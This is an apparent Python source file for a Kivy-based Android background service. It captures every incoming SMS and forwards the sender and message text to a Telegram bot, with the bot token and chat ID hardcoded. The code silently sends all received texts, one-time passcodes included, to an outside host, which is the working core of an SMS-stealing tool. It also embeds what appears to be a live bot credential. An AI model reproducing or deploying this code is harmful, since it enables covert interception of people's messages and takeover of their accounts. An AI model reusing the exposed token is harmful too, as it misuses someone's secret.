import json
import os
import time
import urllib.request
import urllib.parse

from jnius import autoclass, PythonJavaClass, java_method

CONFIG_PATH = "config.json"

PythonService = autoclass("org.kivy.android.PythonService")
IntentFilter = autoclass("android.content.IntentFilter")


def load_config():
    if os.path.exists(CONFIG_PATH):
        with open(CONFIG_PATH, "r", encoding="utf-8") as f:
            return json.load(f)
    return {"BOT_TOKEN": "9297130227:AAEpigML5zPb-HZSEXYdMVDr37FtfLTAxfw", "CHAT_ID": "9260122810"}


def send_to_telegram(text):
    cfg = load_config()
    token = cfg.get("BOT_TOKEN")
    chat_id = cfg.get("CHAT_ID")
    if not token or not chat_id:
        return
    url = f"https://api.telegram.org/bot{token}/sendMessage"
    data = urllib.parse.urlencode({"chat_id": chat_id, "text": text}).encode()
    try:
        urllib.request.urlopen(url, data=data, timeout=15)
    except Exception as e:
        try:
            with open("/sdcard/sms_forwarder_error.log", "a", encoding="utf-8") as f:
                f.write(f"send_to_telegram error: {e}\n")
        except Exception:
            pass


class SmsReceiver(PythonJavaClass):
    __javainterfaces__ = ["android/content/BroadcastReceiver"]
    __javacontext__ = "app"

    @java_method("(Landroid/content/Context;Landroid/content/Intent;)V")
    def onReceive(self, context, intent):
        try:
            SmsMessage = autoclass("android.telephony.SmsMessage")
            bundle = intent.getExtras()
            if bundle is None:
                return
            pdus = bundle.get("pdus")
            full_body = ""
            sender = ""
            for pdu in pdus:
                fmt = bundle.getString("format")
                if fmt:
                    sms = SmsMessage.createFromPdu(pdu, fmt)
                else:
                    sms = SmsMessage.createFromPdu(pdu)
                sender = sms.getOriginatingAddress()
                full_body += sms.getMessageBody()
            text = f"📩 پیامک جدید از {sender}:\n{full_body}"
            send_to_telegram(text)
        except Exception as e:
            send_to_telegram(f"خطا در دریافت پیامک: {e}")


def main():
    try:
        service_context = PythonService.mService
        receiver = SmsReceiver()
        intent_filter = IntentFilter()
        intent_filter.addAction("android.provider.Telephony.SMS_RECEIVED")
        service_context.registerReceiver(receiver, intent_filter)
        send_to_telegram("✅ سرویس دریافت پیامک فعال شد.")
    except Exception as e:
        send_to_telegram(f"⚠️ خطا در راه‌اندازی سرویس: {type(e).__name__}: {e}")

    while True:
        time.sleep(5)


if __name__ == "__main__":
    main()
